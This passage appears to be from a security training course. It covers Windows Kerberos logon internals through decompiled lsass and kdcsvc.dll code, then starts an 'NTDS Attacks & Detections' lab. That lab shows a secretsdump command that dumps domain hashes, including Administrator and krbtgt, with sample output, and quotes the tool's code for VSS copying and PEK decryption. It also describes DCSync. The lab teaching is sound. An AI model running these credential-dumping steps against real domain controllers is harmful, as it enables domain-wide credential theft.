Immediately after session creation, four writes configure the session: slots `0x58` and `0x59` receive credential callback pointers from offsets `0xA` and `0xB` of `pAsRepCred`, flag bit 3 at offset `0x7C` is cleared, and flag bit 1 at offset `0xCC` is cleared. Together, these changes configure the session to use the AS-REP callback path rather than password-based pre-auth when the TGT acquisition code runs later.

```cpp
status = NtAllocateLocallyUniqueId(&LocallyUniqueId);

// <SNIP>

status = KerbCreateLogonSession(
  &LocallyUniqueId, &v368, &v368,
  0i64, 0i64, 0, v47, 0,
  (struct _KERB_LOGON_SESSION **)&pLogonSession);

*((_QWORD *)pLogonSession + 0x58) = *((_QWORD *)pAsRepCred + 0xA);
*((_QWORD *)pLogonSession + 0x59) = *((_QWORD *)pAsRepCred + 0xB);
*((_DWORD *)pLogonSession + 0x7C) &= ~8u;
*((_DWORD *)pLogonSession + 0xCC) &= ~2u;

// <SNIP>
```

In the NGC branch, the function first converts the `SEC_WINNT_AUTH_IDENTITY_VERSION_2` payload into an internal NGC representation via `KerbConvertEx2ToNgcData`, producing a parsed structure at `SourceLuid` and a size in `v354`. Next, the CloudTrust and legacy CloudTrust feature flags are checked to decide whether to use a CloudTrust-specific path or fall back to the standard `KerbCreateCertLogonBuffer` path.

In the non-CloudTrust case, the parsed NGC data is used to populate `v367` (proof blob), `v366` (username), and `v373` (domain) before building the certificate logon buffer.

```cpp
// <SNIP>

status = KerbConvertEx2ToNgcData(v309, a5, (void **)&SourceLuid, &v354);
if ( status < 0 )
  goto LABEL_136;

// <SNIP>
```

After NGC conversion, the function builds a certificate logon buffer using `KerbCreateCertLogonBuffer`. Even if the input is not literally a smart card certificate, the goal is to reuse the certificate logon pathway by packaging the username, domain, and proof blob so the backend can perform key-based pre-authentication and obtain the initial ticket.

If `SourceLuid` at offset zero is non-zero after the call, the function also stamps the logon buffer message type to `0xF` and copies the LUID into the buffer at offset `+9`. This signals to downstream code that this is an NGC-sourced certificate logon rather than a native smart card logon.

```cpp
// <SNIP>

TicketGrantingTicket = KerbCreateCertLogonBuffer(
  &v367, &v366, &v373,
  v39, (size_t)phkResult,
  v33.LowPart,
  v309, &a5);

if ( *v33 )
{
  *(_DWORD *)v309 = 0xF;
  RtlCopyLuid((PLUID)v309 + 9, v33);
}

// <SNIP>
```

For the classic interactive case, the function extracts the password from the Kerberos interactive logon structure via `KerbUnpackLogonInfoPassword`, producing credential material in `v306` that the standard AS exchange will use.

It then checks whether the unpacked password field is actually a protected credential blob by comparing the first 16 bytes of the password buffer against the magic marker `Source2` (initialized at function entry to `{0xC2BE5457, 0x483E82EB, 0x68744EAE, 0x09D514EF}`). If the marker matches, the function calls `LsaIAllowProtectedCredLogon`. If protected logon is not allowed, it returns `STATUS_ACCOUNT_RESTRICTION`.

If protected logon is allowed, the blob is decoded via a vtable dispatch at offset `+0x30` of the redirected logon buffer, and the result is passed to `KerbDecodeSecretEx` to recover the plaintext credential before continuing.

```cpp
// <SNIP>

TicketGrantingTicket = KerbUnpackLogonInfoPassword(
  v21, v18, a5, v50,
  (struct _KERB_PLAINTEXT_PASSWORD *)v306);

if ( LOWORD(v306) >= 0x10u &&
     RtlCompareMemory(*((const void **)&v306 + 1), Source2, 0x10ui64) == 0x10 )
{
  if ( !(unsigned __int8)LsaIAllowProtectedCredLogon() )
  {
    TicketGrantingTicket = 0xC000006E;
    goto LABEL_136;
  }
  ...
  TicketGrantingTicket = KerbDecodeSecretEx(..., (struct _UNICODE_STRING *)&v306);
}

// <SNIP>
```

Once the identity and credential material are normalized (password, smart card or certificate, NGC, or FIDO-assisted data), the function reaches the TGT acquisition decision point.

If no `AsRepCred` is present, it uses the standard `KerbGetTicketGrantingTicket` path. When `v26` is non-zero (DC role), the `v157` output pointer is set to `NULL` instead of `&v327`, which prevents the TGT from being stored in the local ticket cache.

The retry behavior is enabled when byte `0x1F0` of the session has bit 0 set and the first attempt returns `0xC000006A` (wrong password). In that case, the function sets bit 1 at offset `0x7C` of the session object and retries, which changes the pre-authentication mode used in the AS-REQ.

```cpp
// <SNIP>

if ( !AsRepCred )
{
  v157 = &v327;
  if ( v26 )
    v157 = 0i64;

  TicketGrantingTicket = KerbGetTicketGrantingTicket(
    (struct _KERB_LOGON_SESSION *)v296,
    0i64, 0i64, 0i64, 0i64, 0i64,
    0,
    v157,
    (struct _KERB_ENCRYPTION_KEY *)&v361,
    0);

  if ( (*((_BYTE *)v296 + 0x1F0) & 1) != 0 && TicketGrantingTicket == 0xC000006A )
  {
    *((_DWORD *)v296 + 0x7C) |= 2u;
    TicketGrantingTicket = KerbGetTicketGrantingTicket(
      (struct _KERB_LOGON_SESSION *)v296,
      0i64, 0i64, 0i64, 0i64, 0i64,
      0,
      v157,
      (struct _KERB_ENCRYPTION_KEY *)&v361,
      0);
  }
}

// <SNIP>
```

After the TGT acquisition succeeds, the function performs additional ticket work when `v26` is non-zero (DC/KDC role). Before calling `KerbGetServiceTicketEx`, it clears flag bit 0 at offset `0xCC` of the session while holding the session critical section lock, then acquires `KerberosGlobalResource` shared to duplicate the KDC service name into `v342`, and calls `KerbGetOurDomainName` to populate `v356`. The resulting service ticket cache entry is stored in `v312`.

This is separate from the initial TGT and is part of the DC-role logon behavior, where the machine may obtain a service ticket to itself as part of establishing the interactive session.

```cpp
if ( v26 )
{
  status = KerbDuplicateKdcName(&v342, KerbGlobalMitMachineServiceName);
  status = KerbGetOurDomainName(&v356);

  ServiceTicket = KerbGetServiceTicketEx(
    (struct _KERB_LOGON_SESSION *)pLogonSession,
    0i64, 0i64, 0i64, 0i64,
    v342,
    &v356,
    v325 | 1,
    0, 0,
    0i64, 0i64, 0i64,
    &v312,
    &v409,
    (struct _KERB_ENCRYPTION_KEY *)&v361);
}
```

With every credential path resolved, whether through password, smart card, NGC, FIDO, or CloudTrust bootstrapping, and with every allocated object either returned via output parameters or released through the cleanup path at `LABEL_136`, the function ultimately reduces the entire Kerberos logon operation to a single 32-bit status code. The LSA dispatch layer interprets that value as the final `NTSTATUS` result.

```cpp
// <SNIP>

  return (unsigned int)TicketGrantingTicket;
}
```

In the next section, we will look at what happens on the KDC side when it receives an `AS-REQ`, and how it processes the request through the `I_GetASTicket` function in `kdcsvc.dll` to compute and return a TGT.


# Kerberos Internals - Part 2
---

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">For this section, you will need the <code>ACADEMY-CATA-CREDACCESS1</code> machine. Scroll to the bottom of the section and click "<code>Click here to spawn the target system!</code>". Then, connect to the target IP over RDP using the provided credentials. Most of the actions and commands from this point through the end of the section can be reproduced on the target system, giving you a clearer and more complete understanding of the topics covered.</p>
    </div>
</div>

<u>On the test VM, you can find the compiled sample program and tools at the following locations:</u>

- **kdcsvc.dll.i64**: `C:\Users\Administrator\Desktop\Reversing\kdcsvc.dll.i64`

---
## `kdcsvc.dll` - `I_GetASTicket` Internals

`I_GetASTicket` is the KDC-side handler that processes **AS-REQ** requests and generates the corresponding **AS-REP**. It parses and canonicalizes the client and service principals, evaluates the supplied [pre-authentication data](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-kile/ae60c948-fda8-45c2-b1d1-a71b484dd1f7) (for example, `PKINIT`, `PA-ENC-TIMESTAMP`, `FAST`), resolves the target account in Active Directory, enforces logon restrictions, and then builds the initial authentication ticket set. When successful, it creates the TGT and the associated authorization data (including the PAC when applicable), encodes the reply in ASN.1 wire format (optionally `FAST`-armored), and returns the final **AS-REP** buffer to the client.

```cpp
__int64 __fastcall I_GetASTicket(
        int a1,
        struct sockaddr *a2,
        struct KERB_KDC_REQUEST *a3,
        struct _UNICODE_STRING *a4,
        struct _KERB_MESSAGE_BUFFER *a5,
        struct _KERB_MESSAGE_BUFFER *a6,
        struct _KERB_MESSAGE_BUFFER *a7,
        struct KERB_EXT_ERROR *a8,
        PUNICODE_STRING DestinationString,
        struct _UNICODE_STRING *a10,
        struct _UNICODE_STRING *a11,
        struct KrbFastReq *a12,
        struct _KERB_ENCRYPTION_KEY *a13,
        struct KERB_KDC_REQUEST_preauth_data_s **a14,
        struct _KDC_AP_REQUEST_INFO *a15,
        struct _PDC_RSO *a16)
{
  // <SNIP>

```

After initial validation, the function extracts the client principal name from the AS-REQ body and converts it from the Kerberos wire format (`KERB_PRINCIPAL_NAME`) into an internal KDC name structure (`KERB_INTERNAL_NAME`) stored in `v358`. It also builds a readable Unicode representation of the client name into `v386` for audit logging and error reporting. The same conversion is then performed for the server principal name from the request body, producing `v375` and `v355`. Both conversions must succeed before account lookup or pre-authentication processing can continue.

```cpp
// <SNIP>

CertificatePublicKey = KerbConvertPrincipalNameToKdcName(
                         (struct _KERB_INTERNAL_NAME **)&v358,
                         (struct KERB_PRINCIPAL_NAME *)(v22 + 24));
...
CertificatePublicKey = KerbConvertPrincipalNameToKdcName(
                         (struct _KERB_INTERNAL_NAME **)&v375,
                         (struct KERB_KDC_REQUEST_BODY *)((char *)v371 + 48));

// <SNIP>
```

Before performing account lookup, the function scans the pre-authentication data list for a PAC options PA-DATA entry (type 167). If it is present, `KerbCheckPacOptionsPreAuthData` validates the entry and extracts the requested PAC flags into `v368`. These flags influence downstream PAC construction behavior.

```cpp
// <SNIP>

for ( i = v20; i; i = *(struct KERB_KDC_REQUEST_preauth_data_s **)i )
{
  if ( *((_DWORD *)i + 2) == 167 )
    break;
}
v53 = (struct KERB_KDC_REQUEST_preauth_data_s *)((char *)i + 8);
if ( v53 )
{
  v54 = KerbCheckPacOptionsPreAuthData(v53, &v368);
  v26 = v54;
  if ( v26 )
    goto LABEL_844;
}

// <SNIP>
```

The function identifies the [pre-authentication mechanism](https://system32.eventsentry.com/codes/field/PreAuthType) presented by the client by scanning the PA-DATA list for known type tags: type 15 (PA-PK-AS-REQ-OLD, legacy PKINIT), type 16 (PA-PK-AS-REQ, standard PKINIT and smart card or certificate), type 138 (PA-ENCRYPTED-CHALLENGE, FAST armoring), and type 2 (PA-ENC-TIMESTAMP, standard password authentication).

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">According to <a href="https://web.mit.edu/kerberos/krb5-1.12/doc/admin/pkinit.html">the MIT documentation on PKINIT</a>: <i>"PKINIT is a preauthentication mechanism for Kerberos 5 which uses X.509 certificates to authenticate the KDC to clients and vice versa. PKINIT can also be used to enable anonymity support, allowing clients to communicate securely with the KDC or with application servers without authenticating as a particular client principal."</i></p>
    </div>
</div>

```cpp
// <SNIP>

for ( j = v20; j; j = *(struct KERB_KDC_REQUEST_preauth_data_s **)j )
{
  if ( *((_DWORD *)j + 2) == 15 )  // PA-PK-AS-REQ-OLD (legacy PKINIT)
    break;
}

//<SNIP>

for ( k = v20; k; k = *(struct KERB_KDC_REQUEST_preauth_data_s **)k )
{
  if ( *((_DWORD *)k + 2) == 16 )  // PA-PK-AS-REQ (PKINIT, smart card / certificate)
    break;
}

// <SNIP>


for ( m = v20; m; m = *(struct KERB_KDC_REQUEST_preauth_data_s **)m )
{
  if ( *((_DWORD *)m + 2) == 138 )          // PA-ENCRYPTED-CHALLENGE
    break;
}

// <SNIP>
```

`KdcNormalize` canonicalizes the client principal (name plus realm) and resolves it through the KDC lookup path. It handles common forms such as `user@realm` and `DOMAIN\user`, normalizes and compares realms, and can invoke Global Catalog name cracking plus referral logic to support cross-realm and cross-forest scenarios.

```cpp
// <SNIP>

    v96 = KdcNormalize(
            (struct _KERB_INTERNAL_NAME *)PrincipalName,
            0i64,
            RequestRealm,
            0i64,
            v374 | v95,
            v91 | (4 * (unsigned int)v88),
            (struct _SAM_MAPPED_ATTRIBUTE_SET *)v393,
            (unsigned __int8 *)&v350,
            v90,
            (struct _UNICODE_STRING *)v399,
            pExtendedError,
            &UserHandle,
            WhichFields,
            ExtendedFields,
            &UserInfo,
            (struct _SID_AND_ATTRIBUTES_LIST *)&GroupMembership);
    v26 = v96;

// <SNIP>
```

Once the account is resolved, the function enforces account logon restrictions via `KerbCheckLogonRestrictions`. This check covers account expiration, logon hours, and workstation restrictions.

```cpp
// <SNIP>

v26 = KerbCheckLogonRestrictions(
        (_DWORD)v359,
        (unsigned int)&v395,
        (_DWORD)v354,
        v142,
        (__int64)&v410,
        (__int64)&v409,
        (__int64)&v352);

// <SNIP>
```

After additional checks and validation, `BuildTicketAS` constructs the Kerberos ticket. It takes the client and server ticket info structures, the negotiated encryption types, the account validity windows (`v410` and `v409`), and the client address list, and then produces an encoded ticket object at `v456`.

```cpp
// <SNIP>

v210 = BuildTicketAS(
         (struct _KDC_TICKET_INFO *)v399,
         (struct KERB_KDC_REQUEST_BODY *)((char *)v371 + 24),
         (struct _KDC_TICKET_INFO *)v430,
         (struct KERB_KDC_REQUEST_BODY *)((char *)v371 + 48),
         v199,
         &v410,
         &v409,
         &v469,
         v208,
         &v394,
         &v421,
         v371,
         v381,
         v364,
         (struct _UNICODE_STRING *)v442,
         (struct KERB_TICKET *)&v456,
         v360);

// <SNIP>
```

The [PAC](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-pac/166d8064-c863-41e1-9c23-edaaa5f36962) (Privilege Attribute Certificate) is then created via `KdcGetPacAuthData`. The PAC is the authorization-data blob embedded in the ticket and contains the user's SID, group memberships, and logon information.

```cpp
// <SNIP>

PacAuthData = KdcGetPacAuthData(
                v354,
                &v412,
                v423,
                &v427,
                0i64,
                v430,
                v338,
                v340,
                v342,
                v344,
                v345,
                v373,
                &v509,
                0i64,
                &v410,
                &v409,
                v218,
                v537,
                &v416,
                v209);

// <SNIP>
```

`KerbPackTicketEx` serializes the Kerberos reply structure into an ASN.1 wire-format buffer suitable for transmission to the client. If [FAST protection](https://jumpcloud.com/it-index/what-is-flexible-authentication-secure-tunneling-fast) is active for the request, `KdcBuildFastArmoredKdcReply` wraps the KDC response inside a FAST armor layer.

```cpp
// <SNIP>

v246 = KerbPackTicketEx(
         (unsigned int)&v456,
         v423,
         v436,
         (unsigned int)v449,
         (__int64)&v417,
         (__int64)&ProductType);
...
if ( v348 )
{
  v26 = KdcBuildFastArmoredKdcReply(
          v348,
          (struct KERB_KDC_REPLY *)&v446,
          v247,
          (struct _KERB_ENCRYPTION_KEY *)&v478);
}

// <SNIP>
```

On success, `I_GetASTicket` [audits event 672](https://www.ultimatewindowssecurity.com/securitylog/encyclopedia/event.aspx?eventid=672) (when enabled), ASN.1-encodes the final AS-REP (`&v446`), and copies it into the output buffer `v349` to return to the client. It then calls `SuccessfulLogon`, which updates SAM logon statistics (`SamIUpdateLogonStatistics`), may log a protected-user AS event, and performs PDC-related cleanup (replication, bad-password reset, and negative-cache deletion) when applicable. `SuccessfulLogon` returns 0, while `I_GetASTicket` returns the final status as `(unsigned int)CertificatePublicKey`.

```cpp
// <SNIP>

LsaIAuditKdcEvent(
          672i64,   // Event 672 -> Authentication Ticket Granted
          (char *)PrincipalName + 8,
          RequestRealm,
          0i64,
          v40,
          0i64,
          &v369,
          &v363,
          0i64,
          0i64,
          v279,
          0i64,
          0i64,
          v413,
          v414,
          v415,
          0i64,
          0i64,
          0i64,
          0i64);


// <SNIP>

SuccessfulLogon(
  v359,
  v347,
  v522,
  v291,
  (struct _KDC_TICKET_INFO *)v399,
  (struct _KDC_TICKET_INFO *)v430,
  v355,
  v418,
  (struct _KDC_PKI_AUDIT_INFO *)v413,
  v364,
  v56,
  &v395,
  v354,
  v60);
...
return (unsigned int)CertificatePublicKey;

// <SNIP>
```

---

Because the Active Directory domain database (`NTDS.dit`) contains the domain's account and credential material, adversaries often target it to obtain password hashes and other sensitive information. While Active Directory is running, `NTDS.dit` remains locked by the operating system, which prevents it from being copied directly. To bypass this, adversaries may create a snapshot using the **Volume Shadow Copy Service (VSS)** or, in some cases, stop the Active Directory service to release the file lock and then copy the database.

The following tools and techniques are commonly used to locate `NTDS.dit` and extract password hashes:

* **`secretsdump.py` (Impacket)**  
  Extracts credential material from Windows systems and Active Directory, typically **NTLM password hashes** (and sometimes Kerberos keys), by dumping them from sources such as an offline copy of **`NTDS.dit`** or remotely via supported protocols and APIs when permitted. This tool is commonly used for credential auditing and incident response validation.

* **`mimikatz`'s `lsadump::dcsync`**  
  Uses the [DCSync](https://www.thehacker.recipes/ad/movement/credentials/dumping/dcsync) technique to request **replication of credential data** (for example, user NTLM hashes and Kerberos keys) from a Domain Controller through standard AD replication mechanisms, as if the requester were a DC. This requires privileges equivalent to **directory replication rights** (for example, Domain Admin or an account explicitly delegated replication permissions).


# NTDS Attacks & Detections
---

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">For this section, you will need the <code>ACADEMY-CATA-CREDACCESS1</code> machine. Scroll to the bottom of the section and click on "<code>Click here to spawn the target system!</code>". Then, RDP into the target IP using the provided credentials. Most of the actions and commands covered from this point through the end of the section can be replicated on the target system, providing a more complete understanding of the topics presented.</p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **secretsdump.py**: `C:\Users\Administrator\Desktop\impacket-master\examples\secretsdump.py`
- **Invoke-NinjaCopy.ps1**: `C:\Users\Administrator\Desktop\Invoke-NinjaCopy.ps1`
- **splunk.exe**: `C:\Program Files\Splunk\bin\splunk.exe`



---

## NTDS Attack: Impacket `secretsdump`

To extract password hashes from `NTDS.dit`, `secretsdump`’s NTDS module can either use the Volume Shadow Copy Service (VSS) to copy `NTDS.dit` and then extract hashes, or leverage DRSUAPI (Directory Replication Service Remote Protocol). We will start with the first case, where `secretsdump` relies on VSS to create a copy of `NTDS.dit` and then dumps hashes from that copy. The following command shows `secretsdump` executed with the `-use-vss` option.

```shell
C:\Users\Administrator\Desktop\impacket-master\examples>python secretsdump.py -use-vss CORP/Administrator:Passw0rd!@127.0.0.1

<SNIP>

[*] Searching for NTDS.dit
[*] Registry says NTDS.dit is at C:\Windows\NTDS\ntds.dit. Calling vssadmin to get a copy. This might take some time
[*] Using smbexec method for remote execution
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Searching for pekList, be patient
[*] PEK # 0 found and decrypted: 10ee245de380b55d08393eac2eb0e711
[*] Reading and decrypting hashes from \\127.0.0.1\ADMIN$\Temp\rlTOyTzT.tmp
Administrator:500:aad3b435b51404eeaad3b435b51404ee:fc525c9683e8fe067095ba2ddc971889:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DC01$:1000:aad3b435b51404eeaad3b435b51404ee:a85981a4ba073ed96cdbffc91e016c5c:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:6474157101c746c426f6a9f60051afb8:::
[*] Kerberos keys from \\127.0.0.1\ADMIN$\Temp\rlTOyTzT.tmp
Administrator:aes256-cts-hmac-sha1-96:e626b54a5ba374d4df883decb8c6386778c3eb1a762d7d95094eecac139ef508
Administrator:aes128-cts-hmac-sha1-96:0f63d69509ae1bb91f7e7aa44d65d6c4
Administrator:des-cbc-md5:6243bfc7198c0804
DC01$:aes256-cts-hmac-sha1-96:b7b0705d2a175cc7acefd6d043bbbd8b8bbbb6e0b44f389997b0d59610b560b9
DC01$:aes128-cts-hmac-sha1-96:d4f4fd493b5d6e26b90406a95e57fd28
DC01$:des-cbc-md5:0410766bbf57da07
krbtgt:aes256-cts-hmac-sha1-96:520f18f099c02f75cb6ffc7e1b87b63d90f5a24df9472b77a7801dd3cb6192fa
krbtgt:aes128-cts-hmac-sha1-96:db9070f73a1e84692cd84b203bf58444
krbtgt:des-cbc-md5:5102cecb1ccd5898

```


In `secretsdump.py`, NTDS hash dumping begins by checking whether `useVSSMethod` is enabled. If it is, [`saveNTDS` is invoked](https://github.com/fortra/impacket/blob/76ee87746d49522fc9c3f8d8fc8d5b15126d389e/examples/secretsdump.py#L312).

```python
# <SNIP>

if self.__isRemote is True:
    if self.__useVSSMethod and self.__remoteOps is not None and self.__remoteOps.getRRP() is not None:
        NTDSFileName = self.__remoteOps.saveNTDS()
    else:
        NTDSFileName = None
else:
    NTDSFileName = self.__ntdsFile

# <SNIP>
```


The [saveNTDS](https://github.com/fortra/impacket/blob/76ee87746d49522fc9c3f8d8fc8d5b15126d389e/impacket/examples/secretsdump.py#L1217) function begins by querying the remote Registry key `SYSTEM\\CurrentControlSet\\Services\\NTDS\\Parameters` and then reads the `DSA Database file` value to determine the Active Directory database path, i.e., the path of `NTDS.dit`.

```python
def saveNTDS(self):
LOG.info('Searching for NTDS.dit')
# First of all, let's try to read the target NTDS.dit registry entry
try:
    ans = rrp.hOpenLocalMachine(self.__rrp)
    regHandle = ans['phKey']
except:
    # Can't open the root key
    return None

try:
    ans = rrp.hBaseRegOpenKey(self.__rrp, self.__regHandle, 'SYSTEM\\CurrentControlSet\\Services\\NTDS\\Parameters')
    keyHandle = ans['phkResult']
except:
    # Can't open the registry path, assuming no NTDS on the other end
    return None

try:
    dataType, dataValue = rrp.hBaseRegQueryValue(self.__rrp, keyHandle, 'DSA Database file')
    ntdsLocation = dataValue[:-1]
    ntdsDrive = ntdsLocation[:2]
except:
    # Can't open the registry path, assuming no NTDS on the other end
    return None

# <SNIP>
```

Next, `saveNTDS` checks for an existing Volume Shadow Copy via `self.__getLastVSS`. If none is found, it calls [`self.__executeRemote`](https://github.com/fortra/impacket/blob/master/impacket/examples/secretsdump.py#L1251) to create one using `vssadmin create shadow`. It then uses [`self.__executeRemote`](https://github.com/fortra/impacket/blob/76ee87746d49522fc9c3f8d8fc8d5b15126d389e/impacket/examples/secretsdump.py#L1263) again to copy `NTDS.dit` to a temporary file named `tmpFileName`.

```python
# <SNIP>

LOG.info('Registry says NTDS.dit is at %s. Calling vssadmin to get a copy. This might take some time' % ntdsLocation)
LOG.info('Using %s method for remote execution' % self.__execMethod)
# Get the list of remote shadows
shadow, shadowFor, shadowId = self.__getLastVSS(forDrive=ntdsDrive)
if shadow == '' or (shadow != '' and shadowFor != ntdsDrive):
    # No shadow, create one
    self.__executeRemote('%%COMSPEC%% /C vssadmin create shadow /For=%s' % ntdsDrive)
    shadow, shadowFor, shadowId = self.__getLastVSS(forDrive=ntdsDrive)
    shouldRemove = True
    if shadow == '' or shadowFor != ntdsDrive:
        raise Exception('Could not get a VSS')
else:
    # There was already a shadow, let's not delete this
    shouldRemove = False

# Now copy the ntds.dit to the temp directory
tmpFileName = ''.join([random.choice(string.ascii_letters) for _ in range(8)]) + '.tmp'

self.__executeRemote('%%COMSPEC%% /C copy %s%s %%SYSTEMROOT%%\\Temp\\%s' % (shadow, ntdsLocation[2:], tmpFileName))

if shouldRemove is True:
    LOG.debug('Trying to delete shadow copy using command : %%COMSPEC%% /C vssadmin delete shadows /shadow="{%s}" /Quiet' % shadowId)
    self.__executeRemote('%%COMSPEC%% /C vssadmin delete shadows /shadow="{%s}" /Quiet' % shadowId)

# <SNIP>
```

Once the temporary `NTDS.dit` copy is available, `secretsdump` instantiates `NTDSHashes` and invokes [`self.__NTDSHashes.dump`](https://github.com/fortra/impacket/blob/76ee87746d49522fc9c3f8d8fc8d5b15126d389e/examples/secretsdump.py#L326).

```python
def dump(self):

# <SNIP>

# NTDS Extraction we can try regardless of RemoteOperations failing. It might still work
if self.__isRemote is True:
    if self.__useVSSMethod and self.__remoteOps is not None and self.__remoteOps.getRRP() is not None:
        NTDSFileName = self.__remoteOps.saveNTDS()
    else:
        NTDSFileName = None
else:
    NTDSFileName = self.__ntdsFile

self.__NTDSHashes = NTDSHashes(NTDSFileName, bootKey, isRemote=self.__isRemote, history=self.__history,
                                noLMHash=self.__noLMHash, remoteOps=self.__remoteOps,
                                useVSSMethod=self.__useVSSMethod, remoteSSMethodWMINTDS=self.__remoteSSWMINTDS, justNTLM=self.__justDCNTLM,
                                pwdLastSet=self.__pwdLastSet, resumeSession=self.__resumeFileName,
                                outputFileName=self.__outputFileName, justUser=self.__justUser,
                                skipUser=self.__skipUser, ldapFilter=self.__ldapFilter,
                                printUserStatus=self.__printUserStatus)

# <SNIP>
```



`NTDSHashes.dump` calls [`self.__getPek()`](https://github.com/fortra/impacket/blob/76ee87746d49522fc9c3f8d8fc8d5b15126d389e/impacket/examples/secretsdump.py#L3159) to retrieve the PEK (Password Encryption Key). The PEK is used to encrypt and decrypt password hashes, similarly to the SAM key.

```python
# <SNIP>

LOG.info('Dumping Domain Credentials (domain\\uid:rid:lmhash:nthash)')
if self.__useVSSMethod or self.__remoteSSMethodWMINTDS:
    # We start getting rows from the table aiming at reaching
    # the pekList. If we find users records we stored them
    # in a temp list for later process.
    self.__getPek()

# <SNIP>
```


To obtain the PEK, [`self.__getPek`](https://github.com/fortra/impacket/blob/76ee87746d49522fc9c3f8d8fc8d5b15126d389e/impacket/examples/secretsdump.py#L2649) iterates through NTDS ESE rows until it finds a record containing the `pekList` attribute, which is stored in the directory database as an encoded blob; it then converts that value to raw bytes and parses it into the `PEKLIST_ENC` structure to identify the on-disk format. If the header indicates the legacy format (commonly seen up to Windows Server 2012 R2), the code derives a decryption key from the system key (`self.__bootKey`) by hashing the boot key together with the `KeyMaterial` field through 1000 MD5 update rounds, and then uses the resulting digest as an RC4 key to decrypt the `EncryptedPek` payload. The decrypted data is parsed as `PEKLIST_PLAIN`, and the routine slices the resulting `DecryptedPek` buffer into fixed-size `PEK_KEY` entries, extracting each PEK and storing the raw key bytes in `self.__PEK`, which is later used to decrypt per-account secret material, including password hashes, from NTDS records.

```python
def __getPek(self):
    LOG.info('Searching for pekList, be patient')
    peklist = None
    while True:
        try:
            record = self.__ESEDB.getNextRow(self.__cursor, filter_tables=self.__filter_tables_usersecret)
        except:
            LOG.error('Error while calling getNextRow(), trying the next one')
            continue

        if record is None:
            break
        elif record[self.NAME_TO_INTERNAL['pekList']] is not None:
            peklist =  unhexlify(record[self.NAME_TO_INTERNAL['pekList']])
            break
        elif record[self.NAME_TO_INTERNAL['sAMAccountType']] in self.ACCOUNT_TYPES and record[self.NAME_TO_INTERNAL['instanceType']] & 4:    # "The object is writable on this directory":
            # Okey.. we found some users, but we're not yet ready to process them.
            # Let's just store them in a temp list
            self.__tmpUsers.append(record)

    if peklist is not None:
        encryptedPekList = self.PEKLIST_ENC(peklist)
        if encryptedPekList['Header'][:4] == b'\x02\x00\x00\x00':
            # Up to Windows 2012 R2 looks like header starts this way
            md5 = hashlib.new('md5')
            md5.update(self.__bootKey)
            for i in range(1000):
                md5.update(encryptedPekList['KeyMaterial'])
            tmpKey = md5.digest()
            rc4 = ARC4.new(tmpKey)
            decryptedPekList = self.PEKLIST_PLAIN(rc4.encrypt(encryptedPekList['EncryptedPek']))
            PEKLen = len(self.PEK_KEY())
            for i in range(len( decryptedPekList['DecryptedPek'] ) // PEKLen ):
                cursor = i * PEKLen
                pek = self.PEK_KEY(decryptedPekList['DecryptedPek'][cursor:cursor+PEKLen])
                LOG.info("PEK # %d found and decrypted: %s", i, hexlify(pek['Key']).decode('utf-8'))
                self.__PEK.append(pek['Key'])

    # <SNIP>
```

After the PEK is recovered, `NTDSHashes.dump` walks the NTDS database and decrypts the extracted hashes using [`self.__decryptHash`](https://github.com/fortra/impacket/blob/76ee87746d49522fc9c3f8d8fc8d5b15126d389e/impacket/examples/secretsdump.py#L3192) and the PEK.

```python
# <SNIP>

# Now let's keep moving through the NTDS file and decrypting what we find
while True:
    try:
        record = self.__ESEDB.getNextRow(self.__cursor, filter_tables=self.__filter_tables_usersecret)
    except:
        LOG.error('Error while calling getNextRow(), trying the next one')
        continue

    if record is None:
        break
    try:
        if record[self.NAME_TO_INTERNAL['sAMAccountType']] in self.ACCOUNT_TYPES and record[self.NAME_TO_INTERNAL['instanceType']] & 4:    # "The object is writable on this directory"
            self.__decryptHash(record, outputFile=hashesOutputFile)
            if self.__justNTLM is False:
                self.__decryptSupplementalInfo(record, None, keysOutputFile, clearTextOutputFile)

# <SNIP>
```

In the second scenario, `secretsdump` uses [DRSUAPI (Directory Replication Service Remote Protocol)](https://wiki.wireshark.org/DRSUAPI) to retrieve password hashes. This technique is commonly referred to as **DCSync**. The [Directory Replication Service (DRS) Remote Protocol](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-drsr/06205d97-30da-4fdc-a276-3fd831b272e0) is an RPC interface used to replicate and manage Active Directory data, typically between Domain Controllers.

[In order to request user object data](https://github.com/fortra/impacket/blob/76ee87746d49522fc9c3f8d8fc8d5b15126d389e/impacket/examples/secretsdump.py#L3235-L3244), `secretsdump` relies on the [DRSCrackNames](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-drsr/9b4bfb44-6656-4404-bcc8-dc88111658b3) and [DRSGetNCChanges](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-drsr/b63730ac-614c-431c-9501-28d6aca91894) RPC methods. `DRSCrackNames` resolves the target user to its GUID in Active Directory, and `DRSGetNCChanges` requests replication data from a remote Domain Controller.

```python
# <SNIP>

   crackedName = self.__remoteOps.DRSCrackNames(formatOffered, drsuapi.DS_NAME_FORMAT.DS_UNIQUE_ID_NAME, name=self.__justUser)

        if crackedName['pmsgOut']['V1']['pResult']['cItems'] == 1:
            if crackedName['pmsgOut']['V1']['pResult']['rItems'][0]['status'] != 0:
                raise Exception("%s: %s" % system_errors.ERROR_MESSAGES[
                    0x2114 + crackedName['pmsgOut']['V1']['pResult']['rItems'][0]['status']])

            userRecord = self.__remoteOps.DRSGetNCChangesGuid(crackedName['pmsgOut']['V1']['pResult']['rItems'][0]['pName'][:-1])
            #userRecord.dump()
            replyVersion = 'V%d' % userRecord['pdwOutVersion']
            if userRecord['pmsgOut'][replyVersion]['cNumObjects'] == 0:
                raise Exception('DRSGetNCChanges didn\'t return any object!')
        else:
            LOG.warning('DRSCrackNames returned %d items for user %s, skipping' % (
            crackedName['pmsgOut']['V1']['pResult']['cItems'], self.__justUser))
        try:
            self.__decryptHash(userRecord,
                                userRecord['pmsgOut'][replyVersion]['PrefixTableSrc']['pPrefixEntry'],
                                hashesOutputFile)
